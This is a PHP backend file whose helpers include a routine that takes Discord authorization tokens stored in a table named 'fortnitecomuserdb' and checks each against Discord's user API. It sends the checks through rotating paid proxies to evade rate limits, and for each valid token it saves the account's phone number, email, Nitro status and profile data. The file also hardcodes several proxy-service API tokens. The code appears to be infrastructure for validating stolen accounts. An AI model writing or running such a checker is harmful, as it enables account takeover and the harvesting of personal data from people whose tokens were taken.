<?php
namespace api\shared\primary;

use misc\etc;
use misc\cache;

function query2($query, $args = [], $types = null)
{
        static $connection = null;
        static $readOnlyConnection = null;

        global $mysqlRequireSSL;
        global $databaseHost;
        global $databaseUsername;
        global $databasePassword;
        global $databaseName;
        global $readOnlyRegions;

        // use read-only database replica, for lower latency in regions far away from the primary database region
        if(strtolower(substr($query, 0, 6)) == "select" && isset($readOnlyRegions[$_SERVER['SERVER_ADDR']])) {
                if (!$readOnlyConnection) {
                        $readOnlyConnection = new \mysqli();

                        if ($mysqlRequireSSL) {
                                $readOnlyConnection->ssl_set(NULL, NULL, "/etc/ssl/certs/ca-bundle.crt", NULL, NULL);
                        }

                        $readOnlyConnection->real_connect($readOnlyRegions[$_SERVER['SERVER_ADDR']]["host"], $readOnlyRegions[$_SERVER['SERVER_ADDR']]["username"], $readOnlyRegions[$_SERVER['SERVER_ADDR']]["password"], $databaseName);

                        if (!$readOnlyConnection)
                                die($readOnlyConnection->connect_error);

                        $readOnlyConnection->set_charset('utf8');
                }
                $connectionToUse = $readOnlyConnection;
        }
        else {
                if (!$connection) {
                        $connection = new \mysqli();

                        if ($mysqlRequireSSL) {
                                $connection->ssl_set(NULL, NULL, "/etc/ssl/certs/ca-bundle.crt", NULL, NULL);
                        }

                        $connection->real_connect($databaseHost, $databaseUsername, $databasePassword, $databaseName);

                        if (!$connection)
                                die($connection->connect_error);

                        $connection->set_charset('utf8');
                }
                $connectionToUse = $connection;
        }

        if ($types === null && $args !== [])
                $types = str_repeat('s', count($args)); // unless otherwise specified, set type to string

        $stmt = $connectionToUse->prepare($query);

        if (!$stmt)
                die($connectionToUse->error);

        if (strpos($query, '?') !== false)
                $stmt->bind_param($types, ...$args);

        $stmt->execute();

        $query = new \stdClass();
        $query->result = $stmt->get_result();
        $query->num_rows = $query->result->num_rows;
        $query->affected_rows = $stmt->affected_rows;

        $stmt->close();

        return $query;
}

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}
function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

function GetProxy() {
    $url = "https://proxy.webshare.io/api/v2/proxy/list/?mode=direct&page=1&page_size=25";

    $ch = curl_init();

    $webshareTokens = [
        //'token1' => 'm5h97w2ml13ve9nahse7azqhx4k510dq67yh8zj5',
        'token2' => '1pufsyedcdte7hexuja7ctqmylmew4hbm0omxx2y',
        'token3' => '8kgi8d2o6wnovr6v718pos6ikcd8wpeqoy6zp4mu',
        'token4' => 'nze5e1a2cagn0sxuna0dbo9obd4w4xoumxm96ktn',
        'token5' => 'pxe2tfn9v00hnclbvp97nm2akuajyayvtitcphao',
        'token6' => 'p0nnpk9cmwv3ml8w9yo4gs4bzmlaow1g0jzcgegq',
    ];

    $websharetoken = $webshareTokens[array_rand($webshareTokens)];

    $headers = [
        "Authorization: Token $websharetoken"
    ];

    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);

    $response = curl_exec($ch);

    if (curl_errno($ch)) {
        $error_msg = curl_error($ch); // Get the error message
        curl_close($ch);
        return "error 1: " . $error_msg; // Improved error reporting
    }

    $json_result = json_decode($response, true);

    curl_close($ch);

    if (!isset($json_result['results']) || empty($json_result['results'])) {
        $error_msg = curl_error($ch);
        return "error 2: " . $error_msg;
    }

    $modified_proxies = array_map(function ($proxy) use ($websharetoken) {
        $proxy['websharetoken'] = $websharetoken;
        return $proxy;
    }, $json_result['results']);
    
    $valid_proxies = array_filter($modified_proxies, function ($proxy) {
        return isset($proxy['valid']) && $proxy['valid'] === true;
    });

    if (empty($valid_proxies)) {
        return $json_result;
    }

    $random_proxy = $valid_proxies[array_rand($valid_proxies)];

    return json_encode($random_proxy);
}

function SendRequestWithProxy($proxy, $target_url, $headers) {
    $ch = curl_init();

    $proxy_address = $proxy['proxy_address'] . ':' . $proxy['port'];
    $proxy_auth = $proxy['username'] . ':' . $proxy['password'];


    curl_setopt($ch, CURLOPT_URL, $target_url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_PROXY, $proxy_address); // Set proxy address and port
    curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxy_auth); // Set proxy authentication
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);

    $response = curl_exec($ch);

    curl_close($ch);

    return $response;
}

function wh_log_embed($webhook_url, $msg, $un, $color)
{
    $json_data = json_encode([
        "username" => $un,
        "embeds" => [
            [
                "description" => $msg,
                "author" => [
                    "name" => $un
                ],
                "color" => hexdec($color)
            ]
        ]
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

    $ch = curl_init($webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array(
        'Content-type: application/json'
    ));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_exec($ch);
    curl_close($ch);
}

function CheckTokens()
{
    $query = query2("SELECT * FROM `fortnitecomuserdb` ORDER BY `id`");

    $proxy = json_decode(GetProxy(), true);
    $amountoftokenschecked = 0;

    while ($row = mysqli_fetch_assoc($query->result)) {
        $id = $row['id'];
        $creation_time = $row['creation_time'];
        $lastcheck = $row['lastcheck'];
        $AuthToken = DecryptHASHING($row['token'], strval($creation_time));
    
        if (time() - $lastcheck > 28800) {
            $websharetkn = $proxy['websharetoken'];
            $amountoftokenschecked++;

            if ($amountoftokenschecked >= 75) { $proxy = json_decode(GetProxy(), true); $amountoftokenschecked = 0;}

                $headers = [ "Authorization: $AuthToken" ];

                $url = "https://discord.com/api/v9/users/@me";
                
                $response = SendRequestWithProxy($proxy, $url, $headers);
    
                $ResponseArray = json_decode($response, true);
    
                $IsValid = 0;
    
                if (isset($ResponseArray['id']) && $ResponseArray['id'] !== "None") {
                        $IsValid = 1;
                        $phone_decrypted = $ResponseArray['phone'] ?? 'N/A';
                        $phone_decrypted = ltrim($phone_decrypted, '+');
                        $phone = EncryptHASHING($phone_decrypted, strval($creation_time));
                        $email = EncryptHASHING($ResponseArray['email'], strval($creation_time));
                        $globalname = EncryptHASHING($ResponseArray['global_name'], strval($creation_time));
                        $bio = EncryptHASHING($ResponseArray['bio'], strval($creation_time));
                        $avatar = EncryptHASHING($ResponseArray['avatar'], strval($creation_time));
                        $userid = EncryptHASHING($ResponseArray['id'], strval($creation_time));
                        $language = $ResponseArray['locale'];
                        $premium_type = $ResponseArray['premium_type'];
                        $nitro = "";
                        if ($premium_type === 1) {$nitro = "Nitro Classic";}
                        else if ($premium_type === 2) { $nitro = "Nitro Boost"; }
                        else {$nitro = "None";}
                }
    
                query2("UPDATE `fortnitecomuserdb` SET valid = ? WHERE `id` = ?", [$IsValid, $id]);
                if ($IsValid)
                {
                    query2("UPDATE `fortnitecomuserdb` SET phone = ? WHERE `id` = ?", [$phone, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET email = ? WHERE `id` = ?", [$email, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET nitro = ? WHERE `id` = ?", [$nitro, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET language = ? WHERE `id` = ?", [$language, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET globalname = ? WHERE `id` = ?", [$globalname, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET bio = ? WHERE `id` = ?", [$bio, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET avatar = ? WHERE `id` = ?", [$avatar, $id]);
                    query2("UPDATE `fortnitecomuserdb` SET userid = ? WHERE `id` = ?", [$userid, $id]);
                }
    
                query2("UPDATE `fortnitecomuserdb` SET lastcheck = ? WHERE `id` = ?", [time(), $id]);
        }
    }
}

function vpnCheck($ipaddr)
{
        $url = "http://ip-api.com/json/{$ipaddr}?fields=16908288"; // returns fields: proxy,hosting
        
        $curl = curl_init($url);
        curl_setopt($curl, CURLOPT_URL, $url);
        curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
        
        $resp = curl_exec($curl);
        $httpcode = curl_getinfo($curl, CURLINFO_HTTP_CODE);
        $json = json_decode($resp);
        
        if($httpcode == 429) {
                global $logwebhook;
                $json_data = json_encode([
                        // Message
                        "content" => "<@1201852221227012178> IP checking is rate limited",
                        // Username
                        "username" => "UdAuth Logs",
                ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
                $ch = curl_init($logwebhook);
                curl_setopt($ch, CURLOPT_HTTPHEADER, array(
                        'Content-type: application/json'
                ));
                curl_setopt($ch, CURLOPT_POST, 1);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
                curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
                curl_setopt($ch, CURLOPT_HEADER, 0);
                curl_exec($ch);
                curl_close($ch);
                return false;
        }
        if($json->proxy || $json->hosting) {
                return true;
        }
        return false;
}
function getIp()
{
    return etc\sanitize($_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR']);
}
function getSession($sessionid, $secret)
{
    // had to name it 'state' instead of 'session' because Redis wouldn't save key with 'session' in it
    $row = cache\fetch('KeyAuthState:' . $secret . ':' . $sessionid, "SELECT * FROM `sessions` WHERE `id` = ? AND `app` = ? AND `expiry` > ?", [$sessionid, $secret, time()], 0, NULL, "ssi");
    if ($row == "not_found") {
        die(json_encode(array(
            "success" => false,
            "message" => "Session not found. If you get this frequently, ask the developer to use the latest example code"
        )));
    }
    return array(
        "credential" => $row["credential"],
        "enckey" => $row["enckey"],
        "validated" => $row["validated"]
    );
}
